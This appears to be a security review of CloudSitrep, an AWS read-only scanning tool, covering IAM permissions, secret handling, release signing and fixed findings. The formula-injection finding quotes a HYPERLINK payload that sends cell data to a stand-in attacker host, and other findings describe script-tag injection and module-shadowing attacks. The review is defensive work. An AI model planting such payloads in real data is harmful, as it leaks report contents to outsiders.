# CloudSitrep security review

Reviewed 2026-12-15 for v0.12.0 (CloudSitrep code, `run.sh`, the release pipeline, and every bundled third-party package).

## What CloudSitrep can and cannot do

- **Read-only in AWS.** The IAM policy (`policies/cloudsitrep-readonly.json`, generated from the collectors' declared actions) has 188 actions (multi-account scans add `sts:AssumeRole` on the one role name and `organizations:ListAccounts` for the caller only; see `policies/cloudsitrep-hub.json`). All are `Describe*`, `List*`, `Get*` or `BatchGet*` (`inspector2:BatchGetAccountStatus` reads Inspector's status), apart from `iam:GenerateCredentialReport` (asks IAM to build its standard credentials report and changes no configuration; it's in AWS's own `SecurityAudit` policy) and `apigateway:GET`. `apigateway:GET` is limited to the `/restapis` and `/apis` list resources, because on `*` it could read API key values. There are no create, put, update, delete, attach, tag, start, stop or invoke calls (checked by scanning the source code), so a role with this policy can't change anything.
- **No secrets collected.** It doesn't keep Lambda environment variables, EC2 user data, SSM parameter values, access key secrets or API keys. Several read-only actions *return* some of these anyway (listed [below](#what-the-read-only-role-can-read-beyond-the-report)); CloudSitrep receives and discards them. For example, from `ec2:DescribeLaunchTemplateVersions` (needed for Image Age) it reads only the `ImageId`; a test checks that user data never reaches a report. If your launch templates hold secrets in user data, that's worth fixing on its own. For Secrets Manager it calls only `ListSecrets`, which returns names, rotation settings and last-access dates, never `GetSecretValue`. A test checks that the policy contains no `GetSecretValue`, `GetParameter` or `Decrypt`. It doesn't print or store credentials.
- **No outbound traffic except AWS APIs**, over TLS with certificate verification on (boto3's default; it's never turned off). The one exception is Check for updates (`update`, menu choice 7), which runs only when you start it. It asks GitHub for the latest release over HTTPS, and a release-zip copy downloads only from github.com/adamwzl/cloudsitrep. A copy built from git (or run or installed from a clone) runs `git fetch` against whatever remote that checkout has, and rebuilding a git-built copy downloads the pinned packages from PyPI.
- **No shell execution, `eval`, `exec` or pickle**, and no downloads or installs at runtime, except Check for updates (only when you ask). For a release zip it downloads only from github.com/adamwzl/cloudsitrep, refuses a release GitHub doesn't mark immutable, checks the published SHA-256 (`DIGESTS.txt`) and the bundle manifest (`SHA256SUMS`) before swapping folders, and changes nothing without your yes (`update --check` never does). For a git checkout it merges only the commits it showed you (fast-forward), and runs `git` and the checkout's `tools/from-git.sh` with fixed argument lists, never a shell command line.
- **Writes only** to the output folder (`~/cloudsitrep-output` by default), including the data each scan saves for exports (`.cloudsitrep-data`: the same rows as the report, gzip JSON, newest 10 kept; `CLOUDSITREP_SNAPSHOTS=off` turns it off). Every scan runs with `umask 077` and sets each output owner-only (files 600, folders 700), including `pip install` + `--no-zip` runs.
- **HTML report is inert outside the browser and sealed inside it.** It loads nothing (Content-Security-Policy `default-src 'none'`, no external URLs, tested), and AWS data is embedded as JSON with `<`, `>` and `&` escaped and put on screen only with `textContent`, so a tag such as `</script><script>...` or `=HYPERLINK(...)` is displayed, never run (tested). Its CSV download prefixes formula characters with `'`, like the report CSVs.
- **Cost data is read-only too.** `ce:GetCostAndUsage`, `ce:GetCostForecast`, `cost-optimization-hub:ListRecommendations` and `compute-optimizer:Get*Recommendations` only read. CloudSitrep never opts an account in to Compute Optimizer or Cost Optimization Hub (that would be a write); it tells you how. Cost Explorer API requests cost $0.01 each (four per run). Delete and right-size commands in the Cost section are text for an operator, like every other fix command.
- **Shows fixes, never runs them.** Fix commands (`aws ssm send-command`, `aws ec2 modify-instance-metadata-options`, ...) are text in the report for an operator to review. CloudSitrep has no code path that executes them, and its read-only role couldn't.
- **Signed, pinned releases.** Release bundles are signed with Sigstore in GitHub Actions. Every third-party action in the CI and release workflows is pinned by commit SHA (Dependabot proposes updates), so a moved tag can't change what runs with `id-token: write`.

## What the read-only role can read beyond the report

Some read-only actions return more than CloudSitrep reports. The tool keeps only the fields it uses (names, IDs, runtimes, image IDs, settings) and never writes the rest to a report, saved scan, log or history file, but whoever holds the role's credentials can call the same APIs and read it:

- `lambda:ListFunctions` returns each function's **environment variables**.
- `ec2:DescribeLaunchTemplateVersions` and `autoscaling:DescribeLaunchConfigurations` return **user data**.
- `elasticbeanstalk:DescribeConfigurationSettings` returns environment properties, which often hold settings and keys.
- `ssm:ListCommands` returns Run Command **parameters** (inline scripts can hold passwords), and `ssm:ListCommandInvocations` with details returns command **output**. CloudSitrep reads only the operation and status.
- `ssm:GetMaintenanceWindowTask` and `ssm:DescribeMaintenanceWindowTasks` return task **parameters**, and `ssm:DescribeAssociation` returns association **parameters**. CloudSitrep keeps only the patch operation and reboot option.
- `ec2:DescribeVpnConnections` returns the tunnel **pre-shared keys** and the customer gateway configuration.
- `directconnect:DescribeVirtualInterfaces` returns the BGP **authentication key** and the router configuration.
- `cloudfront:ListDistributions` and `cloudfront:ListDistributionsByWebACLId` return each origin's **custom header values**, sometimes used as a shared secret with the origin.
- `securityhub:GetFindings` returns details of the affected resources, which may include **environment variables**. CloudSitrep only counts the findings.

So keep secrets in Secrets Manager or Parameter Store, not in environment variables, user data or environment properties, and treat the scan role's credentials (and the hub identity that can assume the member role) as sensitive. The member role trusts only the named hub role (`HubRoleName`), not every principal in the hub account.

## Release integrity

- Releases are **immutable**: once published, their files and tag can never be replaced or removed, so the zip, `DIGESTS.txt` and the Sigstore bundle of a version can't be swapped later. The release workflow builds from the pushed version tag and attaches the files to a draft; a person checks them and publishes it.
- **`update` installs only a release GitHub marks immutable.** If the flag is missing or false it stops before downloading anything and changes nothing.
- Each zip is signed with Sigstore in GitHub Actions. `gh release verify vX.Y.Z --repo adamwzl/cloudsitrep` and `gh release verify-asset vX.Y.Z cloudsitrep-portable.zip --repo adamwzl/cloudsitrep` check a release and the zip against GitHub's record of it; the Sigstore steps are in [docs/OFFLINE-UPDATE.md](docs/OFFLINE-UPDATE.md) and `CLOUDSHELL.md`.
- The bundled third-party packages are pinned by SHA-256 (`tools/requirements/`) and fetched only from PyPI.

## Git / pip install

`pip install .` from a git clone uses the current `main` branch and resolves boto3 and openpyxl from PyPI unpinned, so it has none of the release zip's checks: no immutable signed release, no SHA-256 manifest, no pinned and hashed packages, no launcher isolation. `tools/from-git.sh` does pin and hash the packages and writes a manifest, but builds whatever the checkout holds, unsigned. Both are fine for trying CloudSitrep or a lab. Use the release zip in production. `git clone --branch vX.Y.Z` pins the source to a release tag.

## Findings and fixes

| # | Severity | Finding | Fix |
|---|---|---|---|
| 1 | **High** | **Spreadsheet formula injection.** A tag, name or description starting with `=`, such as `=HYPERLINK("http://attacker/?d="&A1,"Click")`, became a live formula in the Excel report, and anything starting with `= + - @` did the same in the CSVs once opened in Excel. Anyone able to tag a resource could exfiltrate report data, or trigger DDE/commands, when the report was opened. | Every Excel cell is written as plain text (CloudSitrep never writes formulas). CSV cells starting with `= + - @ TAB CR` are prefixed with `'`, following the OWASP guidance. A regression test plants malicious tags and checks for zero formulas. |
| 2 | **Medium** | **Module shadowing from the launch folder.** `run.sh` used `python -m`, which imports from the current directory first. Starting it from a folder containing, say, `boto3/` or `zipfile.py` ran that code with your AWS credentials. | Python now runs with `-E` (ignores `PYTHON*` variables) and an explicit import path without the current directory; helper calls use `-I` (isolated). Tested with planted `boto3`, `openpyxl`, `cloudsitrep`, `urllib3`, `zipfile` and `warnings` modules: none executed. |
| 3 | **Medium** | **Vulnerable bundled urllib3 2.6.3** (CVE-2026-44431, CVE-2026-44432, CVE-2026-97687/8/9). On Python 3.9 it was also outside the range botocore supports. | Python 3.10+ now gets **urllib3 2.8.0** (no known CVEs). Python 3.9 gets 1.26.20; see the residual risk below. `run.sh` prefers 3.10+ whenever one is installed. |
| 4 | Low | Report files were created with default permissions. | `umask 077`: reports are readable only by the user who ran the scan. |
| 5 | Low | `PYTHONWARNINGS=ignore` hid all warnings, including security ones. | Only boto3's Python-3.9 deprecation notice is suppressed now. |
| 6 | **Medium** | **FIPS gaps in GovCloud.** A hard-coded exception list sent OpenSearch and Security Hub to standard endpoints even though FIPS endpoints exist (`es-fips`, `securityhub-fips`), and an unreachable FIPS endpoint fell back to a non-FIPS one. | The exception list and fallback are removed; the AWS SDK's endpoint rules choose the FIPS endpoint for every service. A test resolves the real hostnames, and every endpoint contacted is written to the audit log. |
| 7 | Info | shellcheck style warnings in `run.sh` (`ls \| grep`, unquoted variable). | Fixed; shellcheck is clean. |
| 12.15-1 | High | Patch compliance counted "reboot pending", "rejected installed" and security non-compliant instances as compliant, inflating the compliance %. | Status follows AWS's patch compliance states: `INSTALLED_PENDING_REBOOT`, `INSTALLED_REJECTED` and critical/security/other non-compliant counts are non-compliant, with the reason in a Why column. |
| 12.15-2 | Medium | Markings were chosen by partition (GovCloud = CUI). | Neutral banner by default everywhere (FOR INTERNAL USE ONLY commercial, COMPANY CONFIDENTIAL GovCloud); CUI is the operator's explicit choice. Changed in 0.22.0: GovCloud is unclassified only (FedRAMP High / DoD IL5), so GovCloud reports are CUI by default and CONFIDENTIAL/SECRET markings are refused there. |
| 12.15-3 | Medium | After a partial run, unread findings showed as resolved and patch aging restarted. | Findings and first-seen dates for an account/region/collector that errored are carried forward as "not re-checked". |
| 12.15-4 | Low | `AuthFailure` treated as "not available"; a bad KEV file silently flagged nothing; STS retried any error against GovCloud; actions pinned by tag; owner-only output only via zip/`run.sh`; SCP-denied regions made every run Partial. | All fixed: AuthFailure is an error; KEV failures are scan errors; STS retries only `InvalidClientTokenId`; actions pinned by SHA; owner-only everywhere; whole regions denied by SCP are listed separately and don't change the status (still treated as unread). |
| 12.18-1 | Low | **FIPS host names that don't exist in GovCloud.** A real GovCloud scan showed the SDK's endpoint rules naming `redshift-fips.<region>.amazonaws.com` and `imagebuilder-fips.<region>.amazonaws.com`, neither of which exists, so Redshift and Image Builder couldn't be read in FIPS mode. | Redshift uses its documented GovCloud FIPS endpoint, `redshift-fips.<region>.api.aws` (AWS General Reference), still FIPS. Image Builder has no FIPS endpoint in GovCloud, so it is skipped with a note; there is still no fallback to a non-FIPS endpoint. Every FIPS host the scan uses in both GovCloud Regions was resolved to find these. |

## Limits of the built-in safeguards

- **Portable launcher (0.11.0).** `run.sh` and `run.cmd` now only find Python; the integrity check, import path and defaults are in `launch.py`, run with `python -I -B -X utf8`. Isolated mode keeps the current folder, the bundle folder (until verified), `PYTHON*` variables and the user site off the import path, so planted `boto3.py` / `hashlib.py` files are never imported (tested on every OS in CI). `.cmd .bat .ps1 .pyd .dll` count as code for the unexpected-file check. Inside the program folders (`cloudsitrep/`, `vendor*/`, `policies/`, `docs/`) any added file fails it, data files included (the AWS SDK reads its endpoints and API models from there); only compiled `.pyc` files in `__pycache__` (never loaded) and Windows' `Thumbs.db` / `desktop.ini` are ignored. At the top of the bundle and in folders you add, only added code, links and `build-info.json` fail it. The only new network activity is one TCP connection to each AWS API host before its first call (`CLOUDSITREP_PROBE=off` disables it); it sends no data and goes nowhere but AWS endpoints.
- **The integrity check catches accidents, not tampering.** `SHA256SUMS` ships inside the bundle it describes, so anyone who can change a file can also regenerate it. The real control is comparing the bundle and manifest digests with the values recorded when the version was approved. They're published in the GitHub Release notes for each version and printed by `./run.sh verify` (`run.cmd verify` on Windows).
- **The audit log is a convenience, not a protected audit record.** It's an append-mode file in the CloudShell home directory, so the user can edit it and AWS removes inactive home directories. CloudTrail is the authoritative record of every API call.
- **Bundled botocore freezes AWS endpoint data** at build time. Regions or FIPS hosts AWS adds later need a newer CloudSitrep release.
- **Workbooks carry no tool name.** Their properties hold the scan status, who scanned, the start time and the handling marking, and nothing that names the tool, its version or the build. The tool, version and build-manifest digest are recorded in the local audit log instead. Properties are informational, not a signature.

## How this was checked

- `bandit -r cloudsitrep`: no issues.
- `shellcheck -S style run.sh`: clean.
- `pip-audit` on every bundled package: no known vulnerabilities in the Python 3.10+ stack.
- An AST scan of all boto3 calls, plus a scan of the IAM policy for non-read actions.
- Manual review: input handling, file paths and names (sanitised), secrets, TLS, subprocess use.
- Regression tests: `tests/test_scan.py::test_formula_injection_neutralised` and the shadowing test described above.

Re-run the checks any time:
```bash
pip install bandit pip-audit
bandit -r cloudsitrep && pip-audit -r <(pip freeze) && pytest
```
